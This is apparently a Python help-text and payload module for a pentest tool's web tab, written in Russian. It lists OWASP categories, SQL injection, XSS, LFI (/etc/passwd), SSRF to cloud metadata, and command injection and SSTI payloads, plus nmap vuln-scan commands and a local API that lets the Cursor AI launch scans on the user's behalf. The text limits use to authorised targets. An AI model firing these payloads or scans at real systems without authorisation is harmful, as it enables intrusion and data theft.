"""Reference / help content for Web Lab pentest tab."""

WEB_LAB_HELP = r"""
╔══════════════════════════════════════════════════════════════════╗
║  WEB LAB — справка (только авторизованные цели)                  ║
╚══════════════════════════════════════════════════════════════════╝

■ Как работать с AI (Cursor)
────────────────────────────
• Кнопка «Снимок AI» сохраняет всё видимое: findings, nmap, логи, хосты, ваши действия.
• Файлы:
  - C:\ProgramData\ProcNetMon\ui_snapshot.txt  (человекочитаемый)
  - C:\ProgramData\ProcNetMon\agent_state.json (полное состояние для AI)
• API для AI:
  - GET  http://127.0.0.1:8765/api/agent/state
  - POST http://127.0.0.1:8765/api/agent/action
    { "action": "analyze", "url": "https://target/" }
    { "action": "scan_start", "url": "https://target/" }
    { "action": "scan_stop", "job_id": "..." }
    { "action": "nmap_start", "host": "target", "ports": "top-100" }
    { "action": "nmap_stop", "job_id": "..." }
    { "action": "attach_pid", "pid": 1234 }
• Cursor может сам читать agent_state.json и выполнять команды как вы.

■ OWASP Top 10 — что искать
────────────────────────────
1. Broken Access Control     — /admin без auth, IDOR ?user_id=1, смена чужого ID
2. Cryptographic Failures    — HTTP login, слабые cookie, секреты в JS, HTTP→HTTPS mix
3. Injection                 — SQLi, XSS, CMD, LDAP, SSTI, header injection
4. Insecure Design           — нет rate limit, предсказуемые token, mass assignment
5. Security Misconfiguration — phpinfo, debug, default creds, dir list, backup в webroot
6. Vulnerable Components     — старый WP/Joomla/Struts/Log4j, устаревший nginx/PHP
7. Auth Failures             — слабый пароль, нет lockout, session fixation, JWT alg=none
8. Integrity Failures        — unsigned updates, CI/CD secrets в репозитории
9. Logging Failures          — нет audit trail, логи с паролями
10. SSRF                     — url= параметр тянет 127.0.0.1 / metadata cloud

■ SQL INJECTION — payloads и признаки
──────────────────────────────────────
Базовые (GET/POST параметры, cookie, заголовки):
' OR '1'='1
' OR 1=1--
" OR 1=1--
' OR '1'='1'--
admin'--
' UNION SELECT NULL--
' UNION SELECT NULL,NULL--
' UNION SELECT username,password FROM users--
1' ORDER BY 1--
1' ORDER BY 10--
' AND 1=CONVERT(int,@@version)--
'; WAITFOR DELAY '0:0:5'--
' OR SLEEP(5)--
1' AND (SELECT * FROM (SELECT(SLEEP(5)))a)--
' AND extractvalue(1,concat(0x7e,version()))--
' AND updatexml(1,concat(0x7e,version()),1)--

Признаки ошибки БД в ответе:
SQL syntax, mysql_fetch, ODBC, ORA-, sqlite_, pg_query, unclosed quotation mark

Blind SQLi: сравнивайте длину/контент ответа и time-based (SLEEP/WAITFOR).

■ XSS — reflected / stored / DOM
────────────────────────────────
<script>alert(1)</script>
"><svg/onload=alert(1)>
'><img src=x onerror=alert(1)>
javascript:alert(1)
"><iframe src=javascript:alert(1)>
<body onload=alert(1)>

Где искать: query string, формы, JSON поля, Referer, User-Agent (если логируется),
ошибки с echo входа, комментарии, профиль пользователя.

■ LFI / path traversal / file inclusion
───────────────────────────────────────
../../../etc/passwd
....//....//etc/passwd
..\\..\\..\\windows\\win.ini
/php://filter/convert.base64-encode/resource=index.php
file:///etc/passwd
?page=../../etc/passwd
?file=....//....//etc/passwd

Признаки: root:x:, [fonts], <?php, содержимое конфигов.
Windows: win.ini, boot.ini, web.config, .env через обход фильтров.

■ SSRF — Server-Side Request Forgery
────────────────────────────────────
http://127.0.0.1/
http://169.254.169.254/latest/meta-data/
http://localhost/admin
http://[::1]/
http://2130706433/   (decimal 127.0.0.1)

Параметры: url, uri, path, src, dest, redirect, proxy, feed, webhook.

■ Sensitive paths — ручная и авто проверка
──────────────────────────────────────────
/.git/HEAD          /.env              /backup.zip
/phpinfo.php        /server-status     /swagger-ui.html
/actuator/env       /wp-config.php.bak /admin
/.svn/entries       /crossdomain.xml   /trace
/robots.txt         /sitemap.xml       /.DS_Store
/wp-json/           /api/v1/users      /debug/default/view

403 ≠ безопасно: часто означает «файл есть, доступ закрыт».

■ HTTP security headers — что означают findings
──────────────────────────────────────────────────
Strict-Transport-Security (HSTS) — принудительный HTTPS, защита downgrade
Content-Security-Policy (CSP)  — ограничение источников script/style
X-Frame-Options                — защита от clickjacking (DENY/SAMEORIGIN)
X-Content-Type-Options: nosniff  — запрет MIME-sniffing
Referrer-Policy                — утечка URL в Referer
Permissions-Policy             — камера/геолокация/microphone
Server / X-Powered-By           — fingerprint (nginx, PHP, ASP.NET)

■ HTTP methods — OPTIONS / TRACE / PUT
──────────────────────────────────────
Опасно если разрешены без auth: PUT, DELETE, PATCH, TRACE, CONNECT.
OPTIONS показывает Allow: — используйте для recon.
Finding «Potentially dangerous HTTP methods» = проверьте вручную с auth.

■ CORS — Cross-Origin Resource Sharing
──────────────────────────────────────
Опасная комбинация:
  Access-Control-Allow-Origin: https://evil.com  (отражает Origin)
  Access-Control-Allow-Credentials: true
Проверяйте Origin: null, поддомены, wildcard с credentials (недопустимо).

■ Secrets / JWT в ответах
───────────────────────────
Ищите в HTML/JS/API: api_key, secret, password, AWS AKIA, private key,
Bearer eyJ..., github token, slack webhook.
JWT: проверьте alg, exp, подпись, kid/jku injection.

■ Java / PHP / ASP fingerprint
──────────────────────────────
PHP:  X-Powered-By: PHP, PHPSESSID, .php URL, phpinfo, Laravel debug
Java: JSESSIONID, Whitelabel Error Page, /actuator/*, Tomcat manager
ASP:  __VIEWSTATE, .aspx, X-AspNet-Version, trace.axd

■ Nmap (встроенный)
───────────────────
ProcNetMon ставит Nmap в tools/nmap/ автоматически.
-sV (версии) и NSE работают без админа (--unprivileged -sT).
-O (OS detect) и UDP — только с правами администратора (ProcNetMon.bat с UAC).

Top 100:    nmap -T4 --open --top-ports 100 -sV host
Top 1000:   nmap -T4 --open --top-ports 1000 -sV host
All TCP:    nmap -T4 --open -p- -sV host
Safe NSE:   nmap --script default,safe host
Vuln NSE:   nmap --script vuln host      (только разрешённая цель)

■ API Client (вкладка API) — памятка
────────────────────────────────────
Откуда брать запрос
• Web Lab → Network: выберите строку → «→ API Client»
• HTTP / MITM: выберите событие → «→ API Client»
• С нуля: вкладка API → Clear → заполните Method / URL / Body

Куда что писать
• Method — GET/POST/PUT/… (из списка)
• URL — полный адрес эндпоинта: http(s)://host:port/path
  Не главная страница «/», а конкретный API path из колонки Path
• Headers — JSON-объект, напр. {"Content-Type":"application/json","Authorization":"Bearer …"}
• Body — тело запроса (JSON / form / raw). Меняйте поля и жмите Send
• × N / пауза мс — автоповтор; Stop — прервать; ответы в «Консоль ответов»
• через MITM — отправка через прокси 127.0.0.1:8888 (видно в Network, работают Rewrite)
• из браузера — fetch() во вкладке Web Lab (cookies/сессия страницы)

Цикл правки
1. Поймайте трафик (MITM ВКЛ + действие на сайте)
2. Network → выбрать запрос → → API Client (форма заполнится)
3. Правьте Body/Headers → Send
4. Смотрите Response; при необходимости → Rule (rewrite) или Save (коллекция)

■ Workflow Web Lab
──────────────────
1. Введите URL → Go (поле адреса редактируется после клика)
2. «Анализ» — tech stack, headers, PHP/Java признаки
3. «Scan» — авто SQLi/XSS/LFI/CORS/headers/secrets/…
4. «Ports» / вкладка Ports — nmap сканирование
5. «Для AI» — сохранить всё видимое для Cursor
6. MITM + Lab CA — HTTPS расшифровка в HTTP tab
7. Network → API Client — правка и повтор запросов

■ Authentication / sessions
───────────────────────────
• Secure / HttpOnly / SameSite у cookies
• Session fixation: меняется ли ID после login
• Logout: инвалидируется ли token на сервере
• Password reset: одноразовость, TTL, token в URL
• MFA bypass: прямой переход на post-auth endpoint

■ IDOR / Broken Access Control
──────────────────────────────
• Менять ID только на тестовых аккаунтах
• GET/POST/PUT/DELETE для чужих объектов
• Mass assignment: role, isAdmin, ownerId, price
• Forced browsing: /admin, /internal, /api/users

■ Command injection / SSTI
──────────────────────────
; | && || `cmd` $(cmd)
; sleep 5   & ping -n 6 127.0.0.1
{{7*7}}  ${7*7}  <%= 7*7 %>  #{7*7}
Не выполнять разрушающие команды. Начинать с time/math canary.

■ API / GraphQL
───────────────
• OpenAPI: /swagger.json, /openapi.json, /v3/api-docs
• GraphQL introspection __schema, batch/alias атаки
• Content-Type confusion: JSON ↔ form ↔ XML
• Rate limit по IP, account, token

■ WebSocket
───────────
• Origin validation при handshake
• Auth после logout
• IDOR в message payload
• Limits размера и частоты

■ Разбор severity в findings
────────────────────────────
critical — подтверждённый захват / RCE / полный обход auth
high     — эксплуатация вероятна (SQLi/XSS с impact, open admin)
medium   — misconfig (HSTS/CSP/methods), sensitive 403/200 paths
low/info — hardening, fingerprint, missing headers
Всегда сохраняйте URL, param, payload, evidence, request/response.

■ Ограничения сканера
─────────────────────
• Не обходит WAF / CAPTCHA / cert pinning
• DOM XSS и blind SQLi — частично
• Только лабораторное тестирование своих систем или с письменного разрешения
"""

SQLI_QUICK = [
    "' OR '1'='1", "' OR 1=1--", "' UNION SELECT NULL--",
    "' AND SLEEP(5)--", "1' ORDER BY 1--", "' AND 1=CONVERT(int,@@version)--",
]

XSS_QUICK = [
    "<script>alert(1)</script>", "\"><svg/onload=alert(1)>",
    "'><img src=x onerror=alert(1)>", "<img src=x onerror=alert`1`>",
]

LFI_QUICK = [
    "../../../etc/passwd", "..\\..\\..\\windows\\win.ini",
    "....//....//etc/passwd", "/etc/passwd",
]
